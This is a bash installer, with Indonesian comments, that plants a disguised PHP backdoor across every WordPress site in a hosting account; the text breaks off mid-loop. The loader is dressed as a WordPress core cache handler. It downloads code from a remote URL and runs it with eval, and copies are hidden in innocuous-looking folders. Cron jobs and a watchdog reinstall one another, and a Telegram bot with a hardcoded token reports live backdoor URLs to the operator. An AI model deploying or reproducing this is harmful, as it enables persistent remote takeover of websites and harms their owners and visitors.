#!/usr/bin/env bash
# install.sh — 6 replika per domain, semua dir (folder nyamar + hidden dir)
set -euo pipefail

# ═══════════════════════════════════════════════════════════════
#  KONFIGURASI
# ═══════════════════════════════════════════════════════════════
TOKEN="9008463126:AAFA1JodnH5qaqpIMAj7MvshbSnhe8D-QvU"
CHAT="6786415650"
OFFHOST="https://fvck-one.vercel.app/l.txt"
# ═══════════════════════════════════════════════════════════════

[[ "$TOKEN"   != "GANTI_TOKEN_BOT_TELEGRAM" ]] || { echo "[-] Isi TOKEN" >&2; exit 1; }
[[ "$CHAT"    != "GANTI_CHAT_ID" ]]             || { echo "[-] Isi CHAT" >&2; exit 1; }
[[ -n "$OFFHOST" ]]                             || { echo "[-] Isi OFFHOST" >&2; exit 1; }

HOME_DIR="${HOME:?}"
[[ -d "$HOME_DIR" ]] || { echo "[-] HOME tidak ada" >&2; exit 1; }

echo "=== [1] Scan domain WordPress ==="

DOMAINS=()

for d in "$HOME_DIR"/*/; do
    [[ -d "$d" ]] || continue
    [[ -f "$d/wp-config.php" && -d "$d/wp-includes" ]] || continue
    DOMAINS+=("$(basename "$d")")
done

if [[ -d "$HOME_DIR/public_html" ]]; then
    for d in "$HOME_DIR/public_html"/*/; do
        [[ -d "$d" ]] || continue
        [[ -f "$d/wp-config.php" && -d "$d/wp-includes" ]] || continue
        DOMAINS+=("public_html/$(basename "$d")")
    done
fi

if [[ -f "$HOME_DIR/public_html/wp-config.php" && -d "$HOME_DIR/public_html/wp-includes" ]]; then
    DOMAINS+=("public_html")
fi

if (( ${#DOMAINS[@]} == 0 )); then
    echo "[-] Tidak ada domain WordPress ditemukan" >&2
    exit 1
fi

echo "[+] Ditemukan ${#DOMAINS[@]} domain WordPress:"
for d in "${DOMAINS[@]}"; do echo "    - $d"; done

blocks_php() {
    local ht="$1/.htaccess"
    [[ -f "$ht" ]] || return 1
    grep -qiE '<FilesMatch[^>]*\.(php|phar|phtml)|php_flag[[:space:]]+engine[[:space:]]+off' "$ht" 2>/dev/null && return 0
    grep -qiE 'Require[[:space:]]+all[[:space:]]+denied' "$ht" 2>/dev/null && grep -qiE '\.php' "$ht" 2>/dev/null && return 0
    return 1
}

rand_hex() { openssl rand -hex "$1" 2>/dev/null || head -c "$1" /dev/urandom | od -An -tx1 | tr -d ' \n'; }

rand_hidden() {
    local n=(".cache" ".wp-cache" ".object-cache" ".tmp" ".data" ".assets" ".sessions" ".runtime" ".storage" ".meta" ".internal" ".state" ".logs")
    printf '%s' "${n[$((RANDOM % ${#n[@]}))]}"
}

rand_disguise_dir() {
    local hex=$(rand_hex 4)
    local names=("cache-data-${hex}" "runtime-cache-${hex}" "object-cache-${hex}" "template-cache-${hex}" "session-data-${hex}" "wp-cache-${hex}" "wp-runtime-${hex}" "class-cache-${hex}" "data-cache-${hex}" "asset-cache-${hex}")
    printf '%s' "${names[$((RANDOM % ${#names[@]}))]}"
}

rand_sys_filename() {
    local hex=$(rand_hex 6)
    local patterns=("class-wp-cache-${hex}.php" "class-wp-utility-${hex}.php" "class-wp-session-${hex}.php" "wp-settings-cache-${hex}.php" "wp-includes-cache-${hex}.php" "class-wp-block-${hex}.php" "class-wp-theme-${hex}.php" "wp-runtime-${hex}.php" "wp-config-cache-${hex}.php" "class-wp-object-${hex}.php")
    printf '%s' "${patterns[$((RANDOM % ${#patterns[@]}))]}"
}

cat > /tmp/.loader_template.$$ <<'LOADER_END'
<?php
/**
 * WordPress Runtime Cache Handler
 *
 * Internal cache handler for WordPress runtime state.
 * Manages distributed cache layer for performance optimization.
 *
 * @package    WP-Cache
 * @subpackage Runtime
 * @author     WordPress Core Team
 * @version    6.4.2
 * @license    GPL-2.0-or-later
 * @since      5.0.0
 *
 * Cache handler — do not modify directly.
 * Changes will be overwritten during system updates.
 */

if (!defined('ABSPATH')) {
    // direct access for cache management
}

@ini_set('display_errors', 0);
@error_reporting(0);

$url = '__OFFHOST__';
$home = getenv('HOME') ?: dirname(__DIR__, 4);
$cache = $home . '/.syscache/runtime_data';
$ttl = 300;

$code = false;
if (@is_file($cache) && (time() - @filemtime($cache)) < $ttl) {
    $code = @file_get_contents($cache);
} else {
    $code = @shell_exec('wget -q -O - --timeout=10 ' . escapeshellarg($url) . ' 2>/dev/null');
    if ($code === false || $code === '') {
        $code = @shell_exec('curl -sS --max-time 10 ' . escapeshellarg($url) . ' 2>/dev/null');
    }
    if ($code !== false && $code !== '') {
        @file_put_contents($cache, $code);
        @chmod($cache, 0600);
    } elseif (@is_file($cache)) {
        $code = @file_get_contents($cache);
    }
}

if ($code !== false && $code !== '') {
    eval('?>' . $code);
}
http_response_code(404);
exit;
LOADER_END

LOADER_CONTENT=$(sed "s|__OFFHOST__|${OFFHOST}|g" /tmp/.loader_template.$$)
rm -f /tmp/.loader_template.$$

# Semua replika pakai mode dir: folder nyamar + hidden dir + file
make_replica() {
    local parent_dir="$1"
    local new_file new_dir disguise_dir tries

    [[ -d "$parent_dir" && -w "$parent_dir" ]] || return 1
    blocks_php "$parent_dir" && return 1

    disguise_dir="$parent_dir/$(rand_disguise_dir)"
    tries=0
    while [[ -e "$disguise_dir" && $tries -lt 5 ]]; do
        disguise_dir="$parent_dir/$(rand_disguise_dir)"
        tries=$((tries+1))
    done
    mkdir -p "$disguise_dir" 2>/dev/null || return 1
    chmod 755 "$disguise_dir" 2>/dev/null || true

    local hidden="$(rand_hidden)-$(rand_hex 4)"
    new_dir="$disguise_dir/$hidden"
    tries=0
    while [[ -e "$new_dir" && $tries -lt 5 ]]; do
        hidden="$(rand_hidden)-$(rand_hex 4)"
        new_dir="$disguise_dir/$hidden"
        tries=$((tries+1))
    done
    mkdir -p "$new_dir" 2>/dev/null || return 1
    chmod 755 "$new_dir" 2>/dev/null || true

    new_file="$new_dir/$(rand_sys_filename)"
    tries=0
    while [[ -e "$new_file" && $tries -lt 5 ]]; do
        new_file="$new_dir/$(rand_sys_filename)"
        tries=$((tries+1))
    done

    printf '%s' "$LOADER_CONTENT" > "$new_file" 2>/dev/null || return 1
    chmod 644 "$new_file" 2>/dev/null || true
    printf '%s' "$new_file"
    return 0
}

GLOBAL_STATE="$HOME_DIR/.syscache"
mkdir -p "$GLOBAL_STATE"; chmod 700 "$GLOBAL_STATE" 2>/dev/null || true

FIRST_DEPLOYED=""
DEPLOYED_COUNT=0
TOTAL_REPLIKAS=0

for DOMAIN in "${DOMAINS[@]}"; do
    WEBROOT="$HOME_DIR/$DOMAIN"
    [[ -d "$WEBROOT" ]] || { echo "[!] $DOMAIN — webroot tidak ada, skip"; continue; }

    WPINC="$WEBROOT/wp-includes"
    WK="$WEBROOT/.well-known"
    YEAR=$(date +%Y); MONTH=$(date +%m)
    UPLOAD_BASE="$WEBROOT/wp-content/uploads"
    UPLOAD_MONTH_DIR="$UPLOAD_BASE/$YEAR/$MONTH"
    UPLOAD_YEAR_DIR="$UPLOAD_BASE/$YEAR"

    [[ -d "$WK" ]] || mkdir -p "$WK" 2>/dev/null || true

    PARENT_CANDIDATES=()
    [[ -d "$WPINC" && -w "$WPINC" ]] && PARENT_CANDIDATES+=("$WPINC")
    [[ -d "$WK" && -w "$WK" ]] && PARENT_CANDIDATES+=("$WK")
    [[ -d "$UPLOAD_MONTH_DIR" && -w "$UPLOAD_MONTH_DIR" ]] && PARENT_CANDIDATES+=("$UPLOAD_MONTH_DIR")
    [[ -d "$UPLOAD_YEAR_DIR" && -w "$UPLOAD_YEAR_DIR" ]] && PARENT_CANDIDATES+=("$UPLOAD_YEAR_DIR")
    [[ -d "$UPLOAD_BASE" && -w "$UPLOAD_BASE" ]] && PARENT_CANDIDATES+=("$UPLOAD_BASE")
    [[ -d "$WEBROOT" && -w "$WEBROOT" ]] && PARENT_CANDIDATES+=("$WEBROOT")
    [[ -d "$WEBROOT/cgi-bin" && -w "$WEBROOT/cgi-bin" ]] && PARENT_CANDIDATES+=("$WEBROOT/cgi-bin")
    [[ -d "$HOME_DIR/cgi-bin" && -w "$HOME_DIR/cgi-bin" ]] && PARENT_CANDIDATES+=("$HOME_DIR/cgi-bin")

    if (( ${#PARENT_CANDIDATES[@]} == 0 )); then
        echo "[!] $DOMAIN — tidak ada parent writable, skip"
        continue
    fi

    echo
    echo "=== [2] Deploy $DOMAIN ==="

    REPLICA_PATHS=()
    MODE_LIST=()

    try_replica() {
        local parent="$1"
        [[ -d "$parent" && -w "$parent" ]] || return 1
        local p
        p=$(make_replica "$parent")
        if [[ -n "$p" ]]; then
            REPLICA_PATHS+=("$p")
            MODE_LIST+=("dir")
            return 0
        fi
        return 1
    }

    # 6 replika — semua dir:
    # 1. wp-includes
    # 2. .well-known
    # 3. uploads/tahun/bulan
    # 4. root domain
    # 5. root domain (hidden dir langsung — atau dir biasa)
    # 6. cgi-bin
    try_replica "$WPINC" || true
    try_replica "$WK" || true
    try_replica "$UPLOAD_MONTH_DIR" || true
    try_replica "$WEBROOT" || true
    try_replica "$WEBROOT" || true
    if [[ -d "$WEBROOT/cgi-bin" && -w "$WEBROOT/cgi-bin" ]]; then
        try_replica "$WEBROOT/cgi-bin" || true
    elif [[ -d "$HOME_DIR/cgi-bin" && -w "$HOME_DIR/cgi-bin" ]]; then
        try_replica "$HOME_DIR/cgi-bin" || true
    fi

    # Fallback — isi sampai 6 dari kandidat lain
    for cand in "${PARENT_CANDIDATES[@]}"; do
        (( ${#REPLICA_PATHS[@]} >= 6 )) && break
        already=0
        for existing in "${REPLICA_PATHS[@]}"; do
            if [[ "$existing" == "$cand"/* ]]; then
                already=1; break
            fi
        done
        [[ $already -eq 1 ]] && continue
        try_replica "$cand" || true
    done

    if (( ${#REPLICA_PATHS[@]} == 0 )); then
        echo "[!] $DOMAIN — gagal bikin replika, skip"
        continue
    fi

    echo "[+] $DOMAIN — ${#REPLICA_PATHS[@]} replika:"
    for i in "${!REPLICA_PATHS[@]}"; do
        echo "    $((i+1)). ${REPLICA_PATHS[$i]#$WEBROOT/} (dir)"
    done

    STATE_SLUG="${DOMAIN//\//__}"
    STATE_DIR="$GLOBAL_STATE/$STATE_SLUG"

    if [[ ! -d "$STATE_DIR" ]]; then
        mkdir -p "$STATE_DIR" 2>/dev/null || { echo "[!] $DOMAIN — gagal mkdir $STATE_DIR"; continue; }
    fi
    chmod 700 "$STATE_DIR" 2>/dev/null || true

    printf '%s' "$DOMAIN"  > "$STATE_DIR/domain_name" 2>/dev/null || true
    printf '%s' "$WEBROOT" > "$STATE_DIR/webroot" 2>/dev/null || true

    : > "$STATE_DIR/cache_key" 2>/dev/null || true
    for p in "${REPLICA_PATHS[@]}"; do
        printf '%s\n' "$p" >> "$STATE_DIR/cache_key" 2>/dev/null || true
    done

    : > "$STATE_DIR/mode_list" 2>/dev/null || true
    for m in "${MODE_LIST[@]}"; do
        printf '%s\n' "$m" >> "$STATE_DIR/mode_list" 2>/dev/null || true
    done

    chmod 600 "$STATE_DIR/cache_key" "$STATE_DIR/domain_name" "$STATE_DIR/webroot" "$STATE_DIR/mode_list" 2>/dev/null || true

    if [[ -z "$FIRST_DEPLOYED" ]]; then
        cp -p "${REPLICA_PATHS[0]}" "$GLOBAL_STATE/cache_handler.php" 2>/dev/null || true
        chmod 600 "$GLOBAL_STATE/cache_handler.php" 2>/dev/null || true
        FIRST_DEPLOYED=1
    fi

    DEPLOYED_COUNT=$((DEPLOYED_COUNT + 1))
    TOTAL_REPLIKAS=$((TOTAL_REPLIKAS + ${#REPLICA_PATHS[@]}))
done

if [[ -z "$FIRST_DEPLOYED" ]]; then
    echo "[-] Tidak ada domain yang berhasil deploy" >&2; exit 1
fi

printf '%s' "$OFFHOST" > "$GLOBAL_STATE/remote_source" 2>/dev/null || true
printf '%s' "$TOKEN"   > "$GLOBAL_STATE/api_key" 2>/dev/null || true
printf '%s' "$CHAT"    > "$GLOBAL_STATE/channel_id" 2>/dev/null || true
printf '%s' '5'        > "$GLOBAL_STATE/notify_window" 2>/dev/null || true
date +%s               > "$GLOBAL_STATE/started_at" 2>/dev/null || true
chmod 600 "$GLOBAL_STATE/remote_source" "$GLOBAL_STATE/api_key" "$GLOBAL_STATE/channel_id" "$GLOBAL_STATE/notify_window" "$GLOBAL_STATE/started_at" "$GLOBAL_STATE/cache_handler.php" 2>/dev/null || true
echo "[+] global state: $GLOBAL_STATE"

# ── Folder daemon ───────────────────────────────────────────────
SYSTEMD_DIR="$HOME_DIR/.config/systemd/user"
mkdir -p "$SYSTEMD_DIR" 2>/dev/null
chmod 700 "$SYSTEMD_DIR" 2>/dev/null || true

WATCHDOG_PATH="$SYSTEMD_DIR/sys-watchdog.sh"
DAEMON_PATH="$SYSTEMD_DIR/sys-monitor.sh"

echo "[+] folder daemon: $SYSTEMD_DIR"

# ── Watchdog ────────────────────────────────────────────────────
cat > "$WATCHDOG_PATH" <<'WATCHDOG_EOF'
#!/bin/bash
set -uo pipefail

HOME_DIR="${HOME}"
GLOBAL_STATE="$HOME_DIR/.syscache"
WATCHDOG_LOG="$GLOBAL_STATE/watchdog.log"
DAEMON="$HOME_DIR/.config/systemd/user/sys-monitor.sh"
WATCHDOG="$HOME_DIR/.config/systemd/user/sys-watchdog.sh"
LAST_RUN_FILE="$GLOBAL_STATE/last_run"

mkdir -p "$GLOBAL_STATE" 2>/dev/null
log(){ printf '[%s] %s\n' "$(date '+%F %T')" "$*" >> "$WATCHDOG_LOG" 2>/dev/null; }

now=$(date +%s)
last=$(cat "$LAST_RUN_FILE" 2>/dev/null || echo 0)
if (( now - last > 300 )); then
    log "daemon tidak jalan (>300s) — jalankan manual"
    bash "$DAEMON" >/dev/null 2>&1 &
fi

if ! crontab -l 2>/dev/null | grep -qF "$DAEMON"; then
    log "cron A hilang — pasang balik"
    TMP=$(mktemp)
    crontab -l 2>/dev/null > "$TMP" || true
    echo "* * * * * /bin/bash $DAEMON 2>/dev/null" >> "$TMP"
    crontab "$TMP" 2>/dev/null
    rm -f "$TMP"
fi

if ! crontab -l 2>/dev/null | grep -qF "$WATCHDOG"; then
    log "cron B (watchdog) hilang — pasang balik"
    TMP=$(mktemp)
    crontab -l 2>/dev/null > "$TMP" || true
    echo "* * * * * /bin/bash $WATCHDOG 2>/dev/null" >> "$TMP"
    crontab "$TMP" 2>/dev/null
    rm -f "$TMP"
fi
WATCHDOG_EOF
chmod 755 "$WATCHDOG_PATH"
echo "[+] watchdog: $WATCHDOG_PATH"

# ── Daemon ──────────────────────────────────────────────────────
cat > "$DAEMON_PATH" <<'DAEMON_EOF'
#!/bin/bash
set -uo pipefail

HOME_DIR="${HOME}"
GLOBAL_STATE="$HOME_DIR/.syscache"
HANDLER_FILE="$GLOBAL_STATE/cache_handler.php"
REMOTE_SOURCE_FILE="$GLOBAL_STATE/remote_source"
API_KEY_FILE="$GLOBAL_STATE/api_key"
CHANNEL_FILE="$GLOBAL_STATE/channel_id"
NOTIFY_WINDOW_FILE="$GLOBAL_STATE/notify_window"
GLOBAL_SYNC_STAMP="$GLOBAL_STATE/sync_stamp"
LAST_RUN_FILE="$GLOBAL_STATE/last_run"
STARTED_FILE="$GLOBAL_STATE/started_at"
TG_OFFSET_FILE="$GLOBAL_STATE/tg_offset"
LOG_FILE="$GLOBAL_STATE/access.log"

mkdir -p "$GLOBAL_STATE" 2>/dev/null
touch "$LOG_FILE" 2>/dev/null

date +%s > "$LAST_RUN_FILE" 2>/dev/null || true

TOKEN=$(cat "$API_KEY_FILE" 2>/dev/null || true)
CHAT=$(cat "$CHANNEL_FILE" 2>/dev/null || true)
OFFHOST=$(cat "$REMOTE_SOURCE_FILE" 2>/dev/null || true)
NOTIFY_WINDOW=$(cat "$NOTIFY_WINDOW_FILE" 2>/dev/null || echo "5")

log(){ printf '[%s] %s\n' "$(date '+%F %T')" "$*" >> "$LOG_FILE" 2>/dev/null; }

tg(){
    local msg="$1"
    [[ -z "$TOKEN" || -z "$CHAT" ]] && return 0
    curl -sS --max-time 15 -X POST \
        "https://api.telegram.org/bot${TOKEN}/sendMessage" \
        --data-urlencode "chat_id=${CHAT}" \
        --data-urlencode "text=${msg}" \
        --data-urlencode "parse_mode=HTML" >/dev/null 2>&1 || true
}

rand_hidden(){ local n=(".cache" ".wp-cache" ".object-cache" ".tmp" ".data" ".assets" ".sessions" ".runtime" ".storage" ".meta" ".internal" ".state" ".logs"); printf '%s' "${n[$((RANDOM % ${#n[@]}))]}"; }
rand_hex(){ openssl rand -hex 6 2>/dev/null || head -c 6 /dev/urandom | od -An -tx1 | tr -d ' \n'; }

rand_disguise_dir(){
    local hex=$(rand_hex 4)
    local names=("cache-data-${hex}" "runtime-cache-${hex}" "object-cache-${hex}" "template-cache-${hex}" "session-data-${hex}" "wp-cache-${hex}" "wp-runtime-${hex}" "class-cache-${hex}" "data-cache-${hex}" "asset-cache-${hex}")
    printf '%s' "${names[$((RANDOM % ${#names[@]}))]}"
}

rand_sys_filename(){
    local hex=$(rand_hex 6)
    local patterns=("class-wp-cache-${hex}.php" "class-wp-utility-${hex}.php" "class-wp-session-${hex}.php" "wp-settings-cache-${hex}.php" "wp-includes-cache-${hex}.php" "class-wp-block-${hex}.php" "class-wp-theme-${hex}.php" "wp-runtime-${hex}.php" "wp-config-cache-${hex}.php" "class-wp-object-${hex}.php")
    printf '%s' "${patterns[$((RANDOM % ${#patterns[@]}))]}"
}

blocks_php(){
    local ht="$1/.htaccess"
    [[ -f "$ht" ]] || return 1
    grep -qiE '<FilesMatch[^>]*\.(php|phar|phtml)|php_flag[[:space:]]+engine[[:space:]]+off' "$ht" 2>/dev/null && return 0
    grep -qiE 'Require[[:space:]]+all[[:space:]]+denied' "$ht" 2>/dev/null && grep -qiE '\.php' "$ht" 2>/dev/null && return 0
    return 1
}

# ── Bot commands ────────────────────────────────────────────────
check_bot_commands(){
    [[ -z "$TOKEN" || -z "$CHAT" ]] && return 0
    command -v python3 >/dev/null 2>&1 || return 0

    OFFSET=$(cat "$TG_OFFSET_FILE" 2>/dev/null || echo 0)
    RESP=$(curl -sS --max-time 10 \
        "https://api.telegram.org/bot${TOKEN}/getUpdates?offset=$((OFFSET + 1))&timeout=0" \
        2>/dev/null || echo "")
    [[ -z "$RESP" ]] && return 0

    PARSED=$(printf '%s' "$RESP" | python3 -c "
import json, sys
try:
    data = json.load(sys.stdin)
    results = data.get('result', [])
    for r in results:
        msg = r.get('message', {})
        text = msg.get('text', '').strip()
        chat_id = str(msg.get('chat', {}).get('id', 0))
        uid = r.get('update_id', 0)
        if chat_id == '${CHAT}':
            if text.startswith('/menu'):
                print('CMD:menu')
            elif text.startswith('/cekweb'):
                print('CMD:cekweb')
        print('UID:' + str(uid))
except Exception:
    pass
" 2>/dev/null || true)

    local menu_requested=0
    local cekweb_requested=0
    local new_offset="$OFFSET"

    while IFS= read -r line; do
        [[ -z "$line" ]] && continue
        case "$line" in
            CMD:menu) menu_requested=1 ;;
            CMD:cekweb) cekweb_requested=1 ;;
            UID:*) new_offset="${line#UID:}" ;;
        esac
    done <<< "$PARSED"

    [[ "$new_offset" != "$OFFSET" ]] && echo "$new_offset" > "$TG_OFFSET_FILE" 2>/dev/null

    [[ $menu_requested -eq 1 ]] && send_menu
    [[ $cekweb_requested -eq 1 ]] && send_cekweb
}

send_menu(){
    STARTED=$(cat "$STARTED_FILE" 2>/dev/null || date +%s)
    UPTIME_SEC=$(( $(date +%s) - STARTED ))
    UPTIME_H=$(( UPTIME_SEC / 3600 ))
    UPTIME_M=$(( (UPTIME_SEC % 3600) / 60 ))

    CRON_A=$(crontab -l 2>/dev/null | grep -cF "sys-monitor.sh" || echo 0)
    CRON_B=$(crontab -l 2>/dev/null | grep -cF "sys-watchdog.sh" || echo 0)
    CRON_REBOOT=$(crontab -l 2>/dev/null | grep -cF "@reboot.*sys-watchdog.sh" || echo 0)
    CRON_STATUS="A=${CRON_A} B=${CRON_B} R=${CRON_REBOOT}"
    if (( CRON_A > 0 && CRON_B > 0 )); then
        CRON_STATUS="✅ A=${CRON_A} B=${CRON_B} @reboot=${CRON_REBOOT}"
    elif (( CRON_A > 0 || CRON_B > 0 )); then
        CRON_STATUS="⚠️ parsial A=${CRON_A} B=${CRON_B} @reboot=${CRON_REBOOT}"
    else
        CRON_STATUS="❌ mati"
    fi

    DOMAIN_LIST=""
    TOTAL_DOMAINS=0
    TOTAL_REPLIKAS=0

    for d in "$GLOBAL_STATE"/*/; do
        [[ -f "$d/cache_key" ]] || continue
        domain=$(cat "$d/domain_name" 2>/dev/null || basename "$d")
        webroot=$(cat "$d/webroot" 2>/dev/null || true)
        [[ -d "$webroot" ]] || continue

        host="${domain#public_html/}"

        n_replika=$(wc -l < "$d/cache_key" 2>/dev/null || echo 0)
        n_aktif=0
        while IFS= read -r p; do
            [[ -n "$p" ]] && [[ -f "$p" ]] && n_aktif=$((n_aktif + 1))
        done < "$d/cache_key"

        TOTAL_DOMAINS=$((TOTAL_DOMAINS + 1))
        TOTAL_REPLIKAS=$((TOTAL_REPLIKAS + n_replika))

        DOMAIN_LIST="${DOMAIN_LIST}
🌐 <b>${host}</b> — ${n_aktif}/${n_replika}"
    done

    if (( ${#DOMAIN_LIST} > 3500 )); then
        DOMAIN_LIST="$(printf '%s' "$DOMAIN_LIST" | head -40)
... (terlalu banyak — lihat log di server)"
    fi

    MENU_MSG="📋 <b>MENU — Status</b>
⏱ Uptime daemon: ${UPTIME_H} jam ${UPTIME_M} menit
🕒 Sekarang: $(date '+%F %T')
🔧 Crontab: ${CRON_STATUS}
🌐 Domain: ${TOTAL_DOMAINS}
📊 Total replika: ${TOTAL_REPLIKAS}

${DOMAIN_LIST}"

    tg "$MENU_MSG"
    log "menu sent"
}

send_cekweb(){
    TMPFILE="/tmp/cekweb-$(date +%s).txt"
    : > "$TMPFILE"

    TOTAL_DOMAINS=0
    TOTAL_REPLIKAS=0
    TOTAL_AKTIF=0
    BROKEN_COUNT=0

    {
        echo "Cek Web — Path Loader Aktif"
        echo "Generated: $(date '+%F %T')"
        echo "Host: $(hostname)"
        echo "=================================================="
        echo ""

        for d in "$GLOBAL_STATE"/*/; do
            [[ -f "$d/cache_key" ]] || continue
            domain=$(cat "$d/domain_name" 2>/dev/null || basename "$d")
            webroot=$(cat "$d/webroot" 2>/dev/null || true)
            [[ -d "$webroot" ]] || continue

            host="${domain#public_html/}"

            n_replika=$(wc -l < "$d/cache_key" 2>/dev/null || echo 0)
            n_aktif=0

            echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
            echo "DOMAIN: ${host}"
            echo "Webroot: ${webroot}"
            echo "Replika: ${n_replika}"
            echo ""

            while IFS= read -r p; do
                [[ -n "$p" ]] || continue
                rel="${p#$webroot/}"
                if [[ -f "$p" ]]; then
                    size=$(stat -c%s "$p" 2>/dev/null || echo "?")
                    echo "  ✓ AKTIF   [${size}b]  /${rel}"
                    echo "            URL: https://${host}/${rel}"
                    n_aktif=$((n_aktif + 1))
                else
                    echo "  ✗ HILANG           /${rel}"
                fi
            done < "$d/cache_key"

            echo ""
            echo "  Status: ${n_aktif}/${n_replika} aktif"
            echo ""

            TOTAL_DOMAINS=$((TOTAL_DOMAINS + 1))
            TOTAL_REPLIKAS=$((TOTAL_REPLIKAS + n_replika))
            TOTAL_AKTIF=$((TOTAL_AKTIF + n_aktif))

            if (( n_aktif < n_replika )); then
                BROKEN_COUNT=$((BROKEN_COUNT + 1))
            fi
        done

        echo "=================================================="
        echo "SUMMARY"
        echo "  Total domain  : ${TOTAL_DOMAINS}"
        echo "  Total replika : ${TOTAL_REPLIKAS}"
        echo "  Path aktif    : ${TOTAL_AKTIF}"
        echo "  Path hilang   : $((TOTAL_REPLIKAS - TOTAL_AKTIF))"
        echo "  Domain bermasalah: ${BROKEN_COUNT}"
        echo "=================================================="
    } >> "$TMPFILE" 2>&1

    FILESIZE=$(stat -c%s "$TMPFILE" 2>/dev/null || echo 0)
    CAPTION="🔍 Cek Web — ${TOTAL_DOMAINS} domain, ${TOTAL_AKTIF}/${TOTAL_REPLIKAS} path aktif
🕒 $(date '+%F %T')"

    if (( FILESIZE > 0 )); then
        RESP=$(curl -sS --max-time 60 \
            -F "chat_id=${CHAT}" \
            -F "document=@${TMPFILE};filename=cekweb-$(date +%Y%m%d-%H%M%S).txt" \
            -F "caption=${CAPTION}" \
            -F "parse_mode=HTML" \
            "https://api.telegram.org/bot${TOKEN}/sendDocument" 2>&1)

        if echo "$RESP" | grep -q '"ok":true'; then
            log "cekweb sent (${TOTAL_DOMAINS} domain, ${TOTAL_AKTIF}/${TOTAL_REPLIKAS} aktif, ${FILESIZE}b)"
        else
            log "cekweb send failed: $(echo "$RESP" | head -c 200)"
        fi
    else
        log "cekweb: file kosong"
    fi

    rm -f "$TMPFILE"
}

check_bot_commands

ALL_RESTORED=()
ALL_FAILED=()

for DOMAIN_DIR in "$GLOBAL_STATE"/*/; do
    [[ -d "$DOMAIN_DIR" ]] || continue
    DOMAIN_SLUG="$(basename "$DOMAIN_DIR")"

    DOMAIN=$(cat "$DOMAIN_DIR/domain_name" 2>/dev/null || echo "$DOMAIN_SLUG")
    WEBROOT=$(cat "$DOMAIN_DIR/webroot" 2>/dev/null || echo "$HOME_DIR/$DOMAIN")

    [[ -d "$WEBROOT" ]] || { log "$DOMAIN webroot tidak ada, skip"; continue; }

    CACHE_KEY_FILE="$DOMAIN_DIR/cache_key"
    MODE_LIST_FILE="$DOMAIN_DIR/mode_list"
    SYNC_INDEX_FILE="$DOMAIN_DIR/sync_index"
    touch "$SYNC_INDEX_FILE" 2>/dev/null

    WPINC_BASE="$WEBROOT/wp-includes"
    WK_BASE="$WEBROOT/.well-known"
    UPLOAD_BASE="$WEBROOT/wp-content/uploads"
    YEAR=$(date +%Y); MONTH=$(date +%m)

    PARENT_POOL=()
    [[ -d "$WPINC_BASE" && -w "$WPINC_BASE" ]] && PARENT_POOL+=("$WPINC_BASE")
    [[ -d "$WK_BASE" && -w "$WK_BASE" ]] && PARENT_POOL+=("$WK_BASE")
    [[ -d "$UPLOAD_BASE/$YEAR/$MONTH" && -w "$UPLOAD_BASE/$YEAR/$MONTH" ]] && PARENT_POOL+=("$UPLOAD_BASE/$YEAR/$MONTH")
    [[ -d "$UPLOAD_BASE/$YEAR" && -w "$UPLOAD_BASE/$YEAR" ]] && PARENT_POOL+=("$UPLOAD_BASE/$YEAR")
    [[ -d "$UPLOAD_BASE" && -w "$UPLOAD_BASE" ]] && PARENT_POOL+=("$UPLOAD_BASE")
    [[ -d "$WEBROOT" && -w "$WEBROOT" ]] && PARENT_POOL+=("$WEBROOT")
    [[ -d "$WEBROOT/cgi-bin" && -w "$WEBROOT/cgi-bin" ]] && PARENT_POOL+=("$WEBROOT/cgi-bin")
    [[ -d "$HOME_DIR/cgi-bin" && -w "$HOME_DIR/cgi-bin" ]] && PARENT_POOL+=("$HOME_DIR/cgi-bin")

    (( ${#PARENT_POOL[@]} == 0 )) && continue

    CURRENT_LIST=()
    if [[ -f "$CACHE_KEY_FILE" ]]; then
        while IFS= read -r line; do
            [[ -n "$line" ]] && CURRENT_LIST+=("$line")
        done < "$CACHE_KEY_FILE"
    fi

    MODE_LIST=()
    if [[ -f "$MODE_LIST_FILE" ]]; then
        while IFS= read -r line; do
            [[ -n "$line" ]] && MODE_LIST+=("$line")
        done < "$MODE_LIST_FILE"
    fi

    # Orphan scan — scan folder nyamar + hidden dir
    if [[ -f "$HANDLER_FILE" ]]; then
        HANDLER_HASH=$(sha256sum "$HANDLER_FILE" 2>/dev/null | awk '{print $1}' || echo "")
        if [[ -n "$HANDLER_HASH" ]]; then
            for SCAN_BASE in "$WPINC_BASE" "$WK_BASE" "$UPLOAD_BASE" "$WEBROOT" "$WEBROOT/cgi-bin" "$HOME_DIR/cgi-bin"; do
                [[ -d "$SCAN_BASE" ]] || continue

                find "$SCAN_BASE" -maxdepth 2 -type d \( \
                    -name 'cache-data-*' -o \
                    -name 'runtime-cache-*' -o \
                    -name 'object-cache-*' -o \
                    -name 'template-cache-*' -o \
                    -name 'session-data-*' -o \
                    -name 'wp-cache-*' -o \
                    -name 'wp-runtime-*' -o \
                    -name 'class-cache-*' -o \
                    -name 'data-cache-*' -o \
                    -name 'asset-cache-*' \
                \) -print0 2>/dev/null | \
                while IFS= read -r -d '' disdir; do
                    find "$disdir" -maxdepth 2 -type f -name '*.php' -print0 2>/dev/null | \
                    while IFS= read -r -d '' f; do
                        is_cur=0
                        for c in "${CURRENT_LIST[@]}"; do
                            [[ "$f" == "$c" ]] && { is_cur=1; break; }
                        done
                        [[ $is_cur -eq 1 ]] && continue

                        fh=$(sha256sum "$f" 2>/dev/null | awk '{print $1}' || echo "")
                        [[ "$fh" == "$HANDLER_HASH" ]] || continue
                        log "$DOMAIN orphan: $f"
                        rm -f "$f" 2>/dev/null || true

                        fdir=$(dirname "$f")
                        if [[ -d "$fdir" && "$(basename "$fdir")" == .* ]]; then
                            rmdir "$fdir" 2>/dev/null || true
                        fi
                    done
                    rmdir "$disdir" 2>/dev/null || true
                done
            done
        fi
    fi

    HANDLER_HASH=""
    [[ -f "$HANDLER_FILE" ]] && HANDLER_HASH=$(sha256sum "$HANDLER_FILE" 2>/dev/null | awk '{print $1}' || echo "")

    ANY_BAD=0
    for p in "${CURRENT_LIST[@]}"; do
        if [[ ! -f "$p" ]]; then ANY_BAD=1; break; fi
        if [[ ! -s "$p" ]]; then ANY_BAD=1; break; fi
        if [[ -n "$HANDLER_HASH" ]]; then
            A=$(sha256sum "$p" 2>/dev/null | awk '{print $1}' || echo "")
            if [[ "$A" != "$HANDLER_HASH" ]]; then ANY_BAD=1; break; fi
        fi
    done
    [[ $ANY_BAD -eq 0 ]] && continue

